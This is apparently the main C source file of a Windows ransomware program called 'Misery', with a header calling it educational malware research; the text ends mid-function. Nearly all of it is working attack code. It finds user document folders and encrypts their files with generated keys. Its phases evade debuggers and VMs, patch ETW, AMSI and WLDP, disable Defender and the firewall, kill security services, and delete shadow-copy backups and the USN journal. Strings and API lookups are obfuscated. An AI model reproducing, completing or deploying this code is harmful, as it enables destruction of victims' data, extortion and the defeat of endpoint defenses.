/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "misery_config.h"
#include "crypto.h"
#include "fileops.h"
#include "defense.h"
#include "security.h"
#include "persistence.h"
#include "utils.h"
#include "ransomnote.h"
#include "defense_unhook.h"
#include "ncrypt/resolver.h"
#include "ncrypt/syscall.h"
#include "ncrypt/strenc.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <stdbool.h>
#include <windows.h>
#include <time.h>
#include <shlobj.h>

#define MAX_TARGETS 100
#define ENCRYPTION_TIMEOUT_MS 300000

/* Encrypted strings — XOR with rotating 4-byte key */
static const BYTE ms_keyfile[] = { 0xCA, 0x52, 0xB1, 0x3D, 0xD5, 0x42, 0xEC, 0x33, 0xC2, 0x42 };
static const BYTE ms_keyfmt[] = { 0x82, 0x48, 0x9E, 0x35, 0xCE, 0x48, 0xA7, 0x2A, 0xDE, 0x15, 0xA9, 0x3D, 0xDE };
static const BYTE ms_notefmt[] = { 0x82, 0x48, 0x9E, 0x0A, 0xE2, 0x7A, 0x86, 0x15, 0xE2, 0x15, 0xB6, 0x20, 0xD3 };
static const BYTE ms_userprof[] = { 0xF2, 0x68, 0x87, 0x0A, 0xF7, 0x69, 0x8D, 0x1E, 0xEE, 0x77, 0x87 };
static const BYTE ms_dlfmt[] = { 0x82, 0x48, 0x9E, 0x1C, 0xC8, 0x4C, 0xAC, 0x34, 0xC8, 0x5A, 0xA6, 0x2B };
static const BYTE ms_ransom[] = { 0xAD, 0x62, 0x8D, 0x0D, 0xF5, 0x1B, 0x84, 0x11, 0xEB, 0x7E, 0x91, 0x78, 0xEF, 0x7A, 0x94, 0x1D, 0x87, 0x79, 0x87, 0x1D, 0xE9, 0x1B, 0x87, 0x16, 0xE4, 0x69, 0x9B, 0x08, 0xF3, 0x7E, 0x86, 0x52, 0xAD, 0x31, 0xC8 };


/* shell32 */
typedef HRESULT (WINAPI *tSHGetFolderPathA)(HWND, int, HANDLE, DWORD, LPSTR);

/* kernel32 / kernelbase */
typedef DWORD  (WINAPI *tGetEnvironmentVariableA)(LPCSTR, LPSTR, DWORD);
typedef DWORD  (WINAPI *tGetFileAttributesA)(LPCSTR);
typedef DWORD  (WINAPI *tGetTempPathA)(DWORD, LPSTR);
typedef DWORD  (WINAPI *tGetCurrentDirectoryA)(DWORD, LPSTR);
typedef HANDLE (WINAPI *tCreateFileA)(
    LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef HANDLE (WINAPI *tCreateFileW)(
    LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef DWORD  (WINAPI *tGetFileSize)(HANDLE, LPDWORD);
typedef BOOL   (WINAPI *tReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef LPVOID (WINAPI *tVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL   (WINAPI *tVirtualFree)(LPVOID, SIZE_T, DWORD);
typedef int    (WINAPI *tMultiByteToWideChar)(UINT, DWORD, LPCCH, int, LPWSTR, int);
typedef int    (WINAPI *tWideCharToMultiByte)(
    UINT, DWORD, LPCWCH, int, LPSTR, int, LPCCH, LPBOOL);
typedef HANDLE (WINAPI *tFindFirstFileExW)(
    LPCWSTR, FINDEX_INFO_LEVELS, LPVOID, FINDEX_SEARCH_OPS, LPVOID, DWORD);
typedef BOOL   (WINAPI *tFindNextFileW)(HANDLE, LPWIN32_FIND_DATAW);
typedef BOOL   (WINAPI *tFindClose)(HANDLE);

/* advapi32 (legacy CryptoAPI) */
typedef BOOL   (WINAPI *tCryptAcquireContextA)(
    HCRYPTPROV*, LPCSTR, LPCSTR, DWORD, DWORD);
typedef BOOL   (WINAPI *tCryptGenRandom)(HCRYPTPROV, DWORD, BYTE*);
typedef BOOL   (WINAPI *tCryptReleaseContext)(HCRYPTPROV, DWORD);

/* ntdll */
typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);


#define MS_PICK(hash, sysc_fn, type) \
    (SyscIsAvailable(hash) ? (type)(void *)(sysc_fn) \
                           : (type)(void *)RslrResolve(H_MOD_NTDLL, hash))

static FARPROC MsResolveK32(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_KERNEL32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}


#define MAX_TARGET_DIRS 16
static char  g_dir_storage[MAX_TARGET_DIRS][MAX_PATH];
const char  *g_target_dirs[MAX_TARGET_DIRS + 1] = { NULL };

static bool InitTargetDirs(void) {
    int idx = 0;

    tSHGetFolderPathA pShGetPath = (tSHGetFolderPathA)(void *)RslrResolve(
        H_MOD_SHELL32, H_FN_SHGETFOLDERPATHA);
    tGetEnvironmentVariableA pGetEnv = (tGetEnvironmentVariableA)(void *)MsResolveK32(
        H_FN_GETENVIRONMENTVARIABLEA);
    tGetFileAttributesA pGetAttr = (tGetFileAttributesA)(void *)MsResolveK32(
        H_FN_GETFILEATTRIBUTESA);

    if (!pShGetPath || !pGetEnv || !pGetAttr) {
        MiseryLog(MISERY_LOG_WARN, "InitTargetDirs: Failed to resolve functions");
        return false;
    }

    static const int folders[] = {
        CSIDL_DESKTOPDIRECTORY,   /* Desktop   */
        CSIDL_PERSONAL,           /* Documents */
        CSIDL_MYPICTURES,         /* Pictures  */
        CSIDL_MYVIDEO,            /* Videos    */
        CSIDL_MYMUSIC,            /* Music     */
    };

    for (int i = 0; i < (int)(sizeof(folders) / sizeof(folders[0])); i++) {
        if (idx >= MAX_TARGET_DIRS) break;
        if (pShGetPath(NULL, folders[i], NULL, 0, g_dir_storage[idx]) == S_OK) {
            g_target_dirs[idx] = g_dir_storage[idx];
            MiseryLog(MISERY_LOG_INFO, "Target[%d]: %s", idx, g_dir_storage[idx]);
            idx++;
        }
    }

    /* Downloads — no CSIDL constant, build from USERPROFILE */
    char profile[MAX_PATH];
    char envName[16];
    SeDec(envName, ms_userprof, sizeof(ms_userprof));
    if (idx < MAX_TARGET_DIRS &&
        pGetEnv(envName, profile, MAX_PATH) > 0) {
        char dlFmt[16];
        SeDec(dlFmt, ms_dlfmt, sizeof(ms_dlfmt));
        snprintf(g_dir_storage[idx], MAX_PATH, dlFmt, profile);
        SecureZeroMemory(dlFmt, sizeof(dlFmt));
        DWORD attr = pGetAttr(g_dir_storage[idx]);
        if (attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_DIRECTORY)) {
            g_target_dirs[idx] = g_dir_storage[idx];
            MiseryLog(MISERY_LOG_INFO, "Target[%d]: %s", idx, g_dir_storage[idx]);
            idx++;
        }
    }
    SecureZeroMemory(envName, sizeof(envName));

    g_target_dirs[idx] = NULL;
    MiseryLog(MISERY_LOG_INFO, "Discovered %d target directories", idx);
    return (idx > 0);
}


static void GenerateRawKey(BYTE *key, DWORD keySize) {
    tCryptAcquireContextA pAcquire = (tCryptAcquireContextA)(void *)RslrResolve(
        H_MOD_ADVAPI32, H_FN_CRYPTACQUIRECONTEXTA);
    tCryptGenRandom pGenRandom = (tCryptGenRandom)(void *)RslrResolve(
        H_MOD_ADVAPI32, H_FN_CRYPTGENRANDOM);
    tCryptReleaseContext pRelease = (tCryptReleaseContext)(void *)RslrResolve(
        H_MOD_ADVAPI32, H_FN_CRYPTRELEASECONTEXT);

    if (!pAcquire || !pGenRandom || !pRelease) {
        MiseryLog(MISERY_LOG_ERROR, "GenerateRawKey: Failed to resolve CryptoAPI");
        return;
    }

    HCRYPTPROV hProv = 0;
    if (pAcquire(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        pGenRandom(hProv, keySize, key);
        pRelease(hProv, 0);
        return;
    }
    /* fallback — should never reach here on Windows */
    HCRYPTPROV hProv2 = 0;
    pAcquire(&hProv2, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT);
    pGenRandom(hProv2, keySize, key);
    pRelease(hProv2, 0);
}

/*
 Save key file in clean hex format to a location OUTSIDE all
 target directories.

  Format:
    <32 hex chars for salt>
    <64 hex chars for key>

  This does  NOT overwrite an existing misery.key.
  If a key file already exists (from a previous encryption run),
  save the new one as "misery.key.new" to preserve the old key.
  This prevents the decryptor from losing the ability to decrypt
  files encrypted by the older run.
  */
static bool SaveKeyFile(const BYTE *rawKey, DWORD keyLen, const BYTE *salt) {
    int savedCount = 0;
    char saltHex[33], keyHex[65];
    bytes_to_hex(salt, SALT_SIZE, saltHex);
    bytes_to_hex(rawKey, keyLen, keyHex);

    tGetTempPathA pGetTemp = (tGetTempPathA)(void *)MsResolveK32(H_FN_GETTEMPPATHA);
    tSHGetFolderPathA pShGetPath = (tSHGetFolderPathA)(void *)RslrResolve(
        H_MOD_SHELL32, H_FN_SHGETFOLDERPATHA);
    tGetCurrentDirectoryA pGetCwd = (tGetCurrentDirectoryA)(void *)MsResolveK32(
        H_FN_GETCURRENTDIRECTORYA);

    char kfFmt[16];
    SeDec(kfFmt, ms_keyfmt, sizeof(ms_keyfmt));

    /*  write key content to a given path */
    #define WRITE_KEY_FILE(path, label) do {                                   \
        FILE *kf = fopen(path, "r");                                          \
        bool exists = (kf != NULL);                                            \
        if (kf) fclose(kf);                                                    \
        char finalPath[MAX_PATH * 2];                                          \
        if (exists) {                                                          \
            snprintf(finalPath, sizeof(finalPath), "%s.new", path);           \
            MiseryLog(MISERY_LOG_INFO,                                         \
                "Key file exists at %s, saving new key as %s.new",             \
                path, path);                                                   \
        } else {                                                               \
            snprintf(finalPath, sizeof(finalPath), "%s", path);               \
        }                                                                      \
        kf = fopen(finalPath, "w");                                            \
        if (kf) {                                                              \
            fprintf(kf, "%s\n%s\n", saltHex, keyHex);                        \
            fclose(kf);                                                        \
            MiseryLog(MISERY_LOG_INFO, "Key saved to: %s", finalPath);        \
            savedCount++;                                                      \
        }                                                                      \
    } while(0)

    /* Location first, %TEMP% */
    char tempPath[MAX_PATH];
    if (pGetTemp && pGetTemp(MAX_PATH, tempPath)) {
        char keyPath[MAX_PATH * 2];
        snprintf(keyPath, sizeof(keyPath), kfFmt, tempPath);
        WRITE_KEY_FILE(keyPath, "TEMP");
    }

    /* Location 2,  Desktop/  */
    char desktop[MAX_PATH];
    if (pShGetPath &&
        pShGetPath(NULL, CSIDL_DESKTOP, NULL, 0, desktop) == S_OK) {
        char keyPath[MAX_PATH * 2];
        snprintf(keyPath, sizeof(keyPath), kfFmt, desktop);
        WRITE_KEY_FILE(keyPath, "Desktop");
    }

    /* Location 3: CWD*/
    char cwd[MAX_PATH];
    if (pGetCwd && pGetCwd(MAX_PATH, cwd)) {
        /* Skip if CWD is same as Desktop or TEMP (avoid duplicate) */
        bool dup = (_stricmp(cwd, desktop) == 0);
        if (!dup && pGetTemp && pGetTemp(MAX_PATH, tempPath)) {
            /* Compare without trailing backslash */
            size_t cwdLen = strlen(cwd);
            size_t tmpLen = strlen(tempPath);
            if (cwdLen > 0 && cwd[cwdLen-1] == '\\') cwdLen--;
            if (tmpLen > 0 && tempPath[tmpLen-1] == '\\') tmpLen--;
            dup = (cwdLen == tmpLen && _strnicmp(cwd, tempPath, cwdLen) == 0);
        }
        if (!dup) {
            char keyPath[MAX_PATH * 2];
            snprintf(keyPath, sizeof(keyPath), kfFmt, cwd);
            WRITE_KEY_FILE(keyPath, "CWD");
        }
    }

    #undef WRITE_KEY_FILE
    SecureZeroMemory(kfFmt, sizeof(kfFmt));
    return savedCount > 0;
}


static FILE *OpenKeyFile(char *outPath, size_t outPathSize) {
    tGetTempPathA pGetTemp = (tGetTempPathA)(void *)MsResolveK32(H_FN_GETTEMPPATHA);
    tSHGetFolderPathA pShGetPath = (tSHGetFolderPathA)(void *)RslrResolve(
        H_MOD_SHELL32, H_FN_SHGETFOLDERPATHA);

    char kfFmt[16];
    SeDec(kfFmt, ms_keyfmt, sizeof(ms_keyfmt));

    char tempPath[MAX_PATH];
    if (pGetTemp && pGetTemp(MAX_PATH, tempPath)) {
        snprintf(outPath, outPathSize, kfFmt, tempPath);
        FILE *kf = fopen(outPath, "r");
        if (kf) { SecureZeroMemory(kfFmt, sizeof(kfFmt)); return kf; }
    }

    char desktop[MAX_PATH];
    if (pShGetPath &&
        pShGetPath(NULL, CSIDL_DESKTOP, NULL, 0, desktop) == S_OK) {
        snprintf(outPath, outPathSize, kfFmt, desktop);
        FILE *kf = fopen(outPath, "r");
        if (kf) { SecureZeroMemory(kfFmt, sizeof(kfFmt)); return kf; }
    }

    char kfName[16];
    SeDec(kfName, ms_keyfile, sizeof(ms_keyfile));
    snprintf(outPath, outPathSize, "%s", kfName);
    SecureZeroMemory(kfName, sizeof(kfName));
    SecureZeroMemory(kfFmt, sizeof(kfFmt));
    FILE *kf = fopen(outPath, "r");
    if (kf) return kf;

    return NULL;
}

/*
  Recursive collector that finds ALL .encrypted files
  and extracts each file's embedded 16-byte salt.

  Populates:
    outFiles[]  — UTF-8 paths of .encrypted files found
    outSalts[]  — 16-byte salt read from each file's header
    outCount    — number of files collected (capped at maxCount)

  Returns true if at least one file was found.
 */

/* Cached API pointers for recursive collector */
static struct {
    tFindFirstFileExW    pFindFirst;
    tFindNextFileW       pFindNext;
    tFindClose           pFindClose;
    tCreateFileW         pCreateFileW;
    tReadFile            pReadFile;
    tWideCharToMultiByte pW2MB;
    tNtClose             pClose;
    bool                 ready;
} g_collect = {0};

static bool CollectEnsureResolved(void) {
    if (g_collect.ready) return true;

    g_collect.pFindFirst  = (tFindFirstFileExW)(void *)MsResolveK32(H_FN_FINDFIRSTFILEEXW);
    g_collect.pFindNext   = (tFindNextFileW)(void *)MsResolveK32(H_FN_FINDNEXTFILEW);
    g_collect.pFindClose  = (tFindClose)(void *)MsResolveK32(H_FN_FINDCLOSE);
    g_collect.pCreateFileW = (tCreateFileW)(void *)MsResolveK32(H_FN_CREATEFILEW);
    g_collect.pReadFile   = (tReadFile)(void *)MsResolveK32(H_FN_READFILE);
    g_collect.pW2MB       = (tWideCharToMultiByte)(void *)MsResolveK32(H_FN_WIDECHARTOMULTIBYTE);
    g_collect.pClose      = MS_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!g_collect.pFindFirst || !g_collect.pFindNext || !g_collect.pFindClose ||
        !g_collect.pCreateFileW || !g_collect.pReadFile || !g_collect.pW2MB ||
        !g_collect.pClose) {
        MiseryLog(MISERY_LOG_ERROR, "CollectEncryptedFiles: Failed to resolve I/O functions");
        return false;
    }

    g_collect.ready = true;
    return true;
}

static bool CollectEncryptedFilesRecursive(const WCHAR *root,
                                           char **outFiles, BYTE (*outSalts)[SALT_SIZE],
                                           int *outCount, int maxCount) {
    if (*outCount >= maxCount) return true;
    if (!CollectEnsureResolved()) return false;

    WCHAR searchPath[FILEOPS_MAX_PATH];
    _snwprintf(searchPath, FILEOPS_MAX_PATH - 1, L"%s\\*", root);

    WIN32_FIND_DATAW fd;
    HANDLE hFind = g_collect.pFindFirst(searchPath, FindExInfoStandard, &fd,
                                         FindExSearchNameMatch, NULL, 0);
    if (hFind == INVALID_HANDLE_VALUE) return false;

    bool anyFound = false;

    do {
        if (wcscmp(fd.cFileName, L".") == 0 || wcscmp(fd.cFileName, L"..") == 0)
            continue;

        WCHAR fullPath[FILEOPS_MAX_PATH];
        _snwprintf(fullPath, FILEOPS_MAX_PATH - 1, L"%s\\%s", root, fd.cFileName);

        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            /* Recurse into subdirectory */
            if (CollectEncryptedFilesRecursive(fullPath, outFiles, outSalts,
                                               outCount, maxCount)) {
                anyFound = true;
            }
        } else {
            /* Check if this file ends with .encrypted */
            size_t len = wcslen(fullPath);
            if (len >= 11 && _wcsicmp(fullPath + len - 10, L".encrypted") == 0) {
                /* Read salt from this file */
                HANDLE hFile = g_collect.pCreateFileW(fullPath, GENERIC_READ,
                    FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                if (hFile != INVALID_HANDLE_VALUE) {
                    DWORD rb = 0;
                    int idx = *outCount;
                    if (idx < maxCount &&
                        g_collect.pReadFile(hFile, outSalts[idx], SALT_SIZE, &rb, NULL) &&
                        rb == SALT_SIZE) {
                        /* Convert path to UTF-8 */
                        outFiles[idx] = (char *)malloc(FILEOPS_MAX_PATH);
                        if (outFiles[idx]) {
                            g_collect.pW2MB(CP_UTF8, 0, fullPath, -1,
                                outFiles[idx], FILEOPS_MAX_PATH, NULL, NULL);
                            (*outCount)++;
                            anyFound = true;
                        }
                    }
                    g_collect.pClose(hFile);
                }
            }
        }
    } while (g_collect.pFindNext(hFind, &fd) != 0 && *outCount < maxCount);

    g_collect.pFindClose(hFind);
    return anyFound;
}


bool MiseryRunDecrypt(const char *keyHex, FILEOPS_STATS *outStats) {
    if (!keyHex || !*keyHex) {
        MiseryLog(MISERY_LOG_ERROR, "Decrypt: No key provided");
        return false;
    }

    MiseryLog(MISERY_LOG_INFO, "Decrypt: Starting with provided key");

    /* Resolve APIs used in this function */
    tMultiByteToWideChar pMB2WC    = (tMultiByteToWideChar)(void *)MsResolveK32(H_FN_MULTIBYTETOWIDECHAR);
    tCreateFileA         pCreateF  = (tCreateFileA)(void *)MsResolveK32(H_FN_CREATEFILEA);
    tGetFileSize         pGetFS    = (tGetFileSize)(void *)MsResolveK32(H_FN_GETFILESIZE);
    tReadFile            pReadF    = (tReadFile)(void *)MsResolveK32(H_FN_READFILE);
    tVirtualAlloc        pVAlloc   = (tVirtualAlloc)(void *)MsResolveK32(H_FN_VIRTUALALLOC);
    tVirtualFree         pVFree    = (tVirtualFree)(void *)MsResolveK32(H_FN_VIRTUALFREE);
    tNtClose             pClose    = MS_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pMB2WC || !pCreateF || !pGetFS || !pReadF || !pVAlloc || !pVFree || !pClose) {
        MiseryLog(MISERY_LOG_ERROR, "Decrypt: Failed to resolve I/O functions");
        return false;
    }

    /* Parse hex key: must be 64 hex characters (32 bytes) */
    size_t hexLen = strlen(keyHex);
    /* Trim trailing whitespace */
    while (hexLen > 0 && (keyHex[hexLen - 1] == '\r' ||
                          keyHex[hexLen - 1] == '\n' ||
                          keyHex[hexLen - 1] == ' '))
        hexLen--;

    if (hexLen != (size_t)RAW_KEY_SIZE * 2) {
        MiseryLog(MISERY_LOG_ERROR,
                  "Decrypt: Key must be %d hex chars (got %zu)",
                  RAW_KEY_SIZE * 2, hexLen);
        return false;
    }

    BYTE rawKey[RAW_KEY_SIZE];
    if (!hex_to_bytes(keyHex, hexLen, rawKey, sizeof(rawKey))) {
        MiseryLog(MISERY_LOG_ERROR, "Decrypt: Failed to parse hex key (hex_to_bytes)");
        return false;
    }

    /* Salt is embedded per-file in the ciphertext header.
     * Collect all .encrypted files, try each file's salt with the provided
     * raw key until HMAC verification passes. */
    #define MAX_SALT_CANDIDATES 64

    char  *files[MAX_SALT_CANDIDATES];
    BYTE   fileSalts[MAX_SALT_CANDIDATES][SALT_SIZE];
    int    totalCount = 0;
    memset(files, 0, sizeof(files));
    memset(fileSalts, 0, sizeof(fileSalts));

    /* Collect all .encrypted files */
    for (int i = 0; g_target_dirs[i] && totalCount < MAX_SALT_CANDIDATES; i++) {
        WCHAR wideRoot[FILEOPS_MAX_PATH];
        pMB2WC(CP_UTF8, 0, g_target_dirs[i], -1,
                wideRoot, FILEOPS_MAX_PATH);
        CollectEncryptedFilesRecursive(wideRoot, files, fileSalts,
                                       &totalCount, MAX_SALT_CANDIDATES);
    }

    if (totalCount == 0) {
        MiseryLog(MISERY_LOG_WARN, "Decrypt: No .encrypted files found");
        if (outStats) {
            outStats->filesSucceeded = 0;
            outStats->filesFailed = 0;
            outStats->bytesProcessed = 0;
        }
        return true; /* Nothing to decrypt is not a failure */
    }

    MiseryLog(MISERY_LOG_INFO,
              "Decrypt: Found %d .encrypted file(s), testing key against each...",
              totalCount);

    /*
      Try each file's salt until we find one where HMAC verification
      passes. This is the CORRECT approach because:
        - Each encryption run uses a unique random salt
        - The same raw key with different salts produces different AES/HMAC keys
        - Only the correct (key, salt) pair will pass HMAC
     */
    int    matchedIdx   = -1;
    BYTE   matchedSalt[SALT_SIZE] = {0};
    char   matchedPath[FILEOPS_MAX_PATH] = {0};

    for (int i = 0; i < totalCount; i++) {
        char saltHex[33];
        bytes_to_hex(fileSalts[i], SALT_SIZE, saltHex);
        MiseryLog(MISERY_LOG_INFO,
                  "Decrypt: Trying salt[%d/%d]=%s from %s",
                  i + 1, totalCount, saltHex, files[i]);

        /* Initialize crypto with rawKey + this file's salt */
        CleanupCrypto();
        CRYPTO_ERROR cerr = InitCryptoRaw(rawKey, RAW_KEY_SIZE, fileSalts[i]);
        if (cerr != CRYPTO_SUCCESS) {
            MiseryLog(MISERY_LOG_WARN,
                      "Decrypt: InitCryptoRaw failed for salt[%d]: %s",
                      i + 1, GetErrorString(cerr));
            continue;
        }

        /* Test-decrypt this file */
        HANDLE hTest = pCreateF(files[i], GENERIC_READ, FILE_SHARE_READ,
                                NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hTest == INVALID_HANDLE_VALUE) {
            MiseryLog(MISERY_LOG_WARN, "Decrypt: Cannot open %s, skipping", files[i]);
            continue;
        }

        DWORD fs = pGetFS(hTest, NULL);
        if (fs == INVALID_FILE_SIZE || fs == 0 || fs > 10 * 1024 * 1024) {
            MiseryLog(MISERY_LOG_WARN,
                      "Decrypt: File %s has invalid size (%lu), skipping",
                      files[i], fs);
            pClose(hTest);
            continue;
        }

        BYTE *testBuf = (BYTE *)pVAlloc(NULL, fs, MEM_COMMIT, PAGE_READWRITE);
        BYTE *testOut = (BYTE *)pVAlloc(NULL, fs, MEM_COMMIT, PAGE_READWRITE);

        bool thisMatch = false;
        if (testBuf && testOut) {
            DWORD rd = 0;
            if (pReadF(hTest, testBuf, fs, &rd, NULL) && rd == fs) {
                DWORD outLen = 0;
                cerr = DecryptBuffer(GetCryptoCtx(), testBuf, fs,
                                     testOut, &outLen);
                if (cerr == CRYPTO_SUCCESS) {
                    MiseryLog(MISERY_LOG_INFO,
                              "Decrypt: KEY VERIFIED with salt[%d]=%s (%lu bytes decrypted)",
                              i + 1, saltHex, outLen);
                    thisMatch = true;
                } else {
                    MiseryLog(MISERY_LOG_INFO,
                              "Decrypt: salt[%d]=%s HMAC mismatch (%s), trying next...",
                              i + 1, saltHex, GetErrorString(cerr));
                }
            }
        }

        if (testBuf) pVFree(testBuf, 0, MEM_RELEASE);
        if (testOut) pVFree(testOut, 0, MEM_RELEASE);
        pClose(hTest);

        if (thisMatch) {
            matchedIdx = i;
            memcpy(matchedSalt, fileSalts[i], SALT_SIZE);
            snprintf(matchedPath, sizeof(matchedPath), "%s", files[i]);
            break;
        }
    }

    /* Cleanup collected file paths */
    for (int i = 0; i < totalCount; i++) {
        if (files[i]) free(files[i]);
    }

    if (matchedIdx < 0) {
        /* No file's salt matched — the key is genuinely wrong */
        MiseryLog(MISERY_LOG_ERROR,
                  "Decrypt: KEY INCORRECT — tested %d file(s), none matched",
                  totalCount);
        CleanupCrypto();
        SecureZeroMemory(rawKey, sizeof(rawKey));
        return false;
    }

    MiseryLog(MISERY_LOG_INFO,
              "Decrypt: Key verified using file: %s (salt index %d)",
              matchedPath, matchedIdx + 1);

    /* Crypto context is already initialized with the matching salt.
     * Proceed to full decryption. */

    /* Key is valid — run full decryption */
    FILEOPS_CONFIG cfg = {0};
    cfg.threadCount   = 8;
    cfg.ioBufferSize  = (64 * 1024);
    cfg.flags         = FILEOPS_FLAG_RECURSIVE;
    cfg.pfnShouldSkip = FileOps_DefaultShouldSkip;
    cfg.crypto_ctx    = GetCryptoCtx();
    cfg.decryptMode   = true;

    FILEOPS_CTX *fctx = FileOps_CreateContext(&cfg);
    if (!fctx) {
        MiseryLog(MISERY_LOG_ERROR, "Decrypt: Failed to create FileOps context");
        CleanupCrypto();
        SecureZeroMemory(rawKey, sizeof(rawKey));
        return false;
    }

    for (int i = 0; g_target_dirs[i]; i++) {
        WCHAR widePath[FILEOPS_MAX_PATH];
        pMB2WC(CP_UTF8, 0, g_target_dirs[i], -1,
                widePath, FILEOPS_MAX_PATH);
        MiseryLog(MISERY_LOG_INFO, "Decrypt: Queuing directory: %s",
                  g_target_dirs[i]);
        FileOps_TraverseAndQueue(fctx, widePath);
    }

    MiseryLog(MISERY_LOG_INFO, "Decrypt: Waiting for decryption to complete...");
    FileOps_WaitForCompletion(fctx);

    if (outStats) FileOps_GetStats(fctx, outStats);

    FILEOPS_STATS stats;
    FileOps_GetStats(fctx, &stats);
    MiseryLog(MISERY_LOG_INFO,
              "Decrypt: Complete — %lld OK, %lld failed, %lld bytes",
              stats.filesSucceeded, stats.filesFailed, stats.bytesProcessed);

    FileOps_DestroyContext(fctx);
    CleanupCrypto();
    SecureZeroMemory(rawKey, sizeof(rawKey));
    return true;
}


static bool ExecutePhaseAntiAnalysis(void) {
    MiseryLog(MISERY_LOG_INFO, "Starting ANTI-ANALYSIS phase...");
    bool success = true;
    if (DefenseCheckDebugger()) {
        MiseryLog(MISERY_LOG_WARN, "Debugger detected! Aborting.");
        return false;
    }
    if (DefenseDetectAnalysisTools()) {
        MiseryLog(MISERY_LOG_WARN, "Analysis tools detected!");
        success = false;
    }
    if (DefenseDetectVirtualMachine()) {
        MiseryLog(MISERY_LOG_WARN, "VM detected!");
        success = false;
    }
    return MiseryPhaseTransition(PHASE_ANTI_ANALYSIS, success);
}

static bool ExecutePhaseDefensePatching(void) {
    MiseryLog(MISERY_LOG_INFO, "Starting DEFENSE PATCHING phase");
    bool success = true;
    if (!DefensePatchETW())        { MiseryLog(MISERY_LOG_WARN, "ETW patch failed");  success = false; }
    if (!DefensePatchAMSI())       { MiseryLog(MISERY_LOG_WARN, "AMSI patch failed"); success = false; }
    if (!DefensePatchWLDP())       { MiseryLog(MISERY_LOG_WARN, "WLDP patch failed"); success = false; }
    DefenseHideFromDebugger();
    DefenseResetSecurityChecks();
    return MiseryPhaseTransition(PHASE_DEFENSE_DISABLE, success);
}

static bool ExecutePhaseSecurityDisable(void) {
    MiseryLog(MISERY_LOG_INFO, "Starting SECURITY DISABLE phase...");
    bool success = true;
    if (!SecurityDisableDefender())      { MiseryLog(MISERY_LOG_WARN, "Defender disable failed");  success = false; }
    if (!SecurityKillSecurityServices()) { MiseryLog(MISERY_LOG_WARN, "Svc kill failed");          success = false; }
    if (!SecurityDisableFirewall())      { MiseryLog(MISERY_LOG_WARN, "Firewall disable failed");  success = false; }
    return MiseryPhaseTransition(PHASE_DEFENSE_DISABLE, success);
}

static bool ExecutePhaseBackupDestroy(void) {
    MiseryLog(MISERY_LOG_INFO, "Starting BACKUP DESTROY phase");
    bool success = true;
    if (!UtilsNukeBackups())     { MiseryLog(MISERY_LOG_WARN, "VSS nuke failed");  success = false; }
    if (!UtilsWipeUSNJournal())  { MiseryLog(MISERY_LOG_WARN, "USN wipe failed");  success = false; }
    return MiseryPhaseTransition(PHASE_BACKUP_DESTROY, success);
}

static bool ExecutePhaseEncryption(void) {
    MiseryLog(MISERY_LOG_INFO, "Starting ENCRYPTION phase");
    bool success = true;

    CRYPTO_CTX *crypto_ctx = GetCryptoCtx();
    if (!crypto_ctx || !crypto_ctx->initialized) {
        MiseryLog(MISERY_LOG_ERROR, "Crypto context not initialized!");
        return MiseryPhaseTransition(PHASE_ENCRYPTION, false);
    }

    tMultiByteToWideChar pMB2WC = (tMultiByteToWideChar)(void *)MsResolveK32(
        H_FN_MULTIBYTETOWIDECHAR);
    if (!pMB2WC) {
        MiseryLog(MISERY_LOG_ERROR, "Encryption: Failed to resolve MultiByteToWideChar");
        return MiseryPhaseTransition(PHASE_ENCRYPTION, false);
    }

    FILEOPS_CONFIG cfg = {0};
    cfg.threadCount   = 8;
    cfg.ioBufferSize  = (64 * 1024);
    cfg.flags         = FILEOPS_FLAG_RECURSIVE;
    cfg.pfnShouldSkip = FileOps_DefaultShouldSkip;
    cfg.crypto_ctx    = crypto_ctx;
    cfg.decryptMode   = false;

    FILEOPS_CTX *fctx = FileOps_CreateContext(&cfg);
    if (!fctx) {
        MiseryLog(MISERY_LOG_ERROR, "Failed to create FileOps context");
        return MiseryPhaseTransition(PHASE_ENCRYPTION, false);
    }

    for (int i = 0; g_target_dirs[i]; i++) {
        WCHAR widePath[FILEOPS_MAX_PATH];
        pMB2WC(CP_UTF8, 0, g_target_dirs[i], -1,
                widePath, FILEOPS_MAX_PATH);
        FileOps_TraverseAndQueue(fctx, widePath);
    }

    FileOps_WaitForCompletion(fctx);

    FILEOPS_STATS stats = {0};
    FileOps_GetStats(fctx, &stats);

    MiseryLog(MISERY_LOG_INFO,
              "Encryption stats: %lld bytes, %lld succeeded, %lld failed",
              stats.bytesProcessed, stats.filesSucceeded, stats.filesFailed);

    g_misery_ctx.filesEncrypted = (DWORD)stats.filesSucceeded;
    g_misery_ctx.filesFailed    = (DWORD)stats.filesFailed;
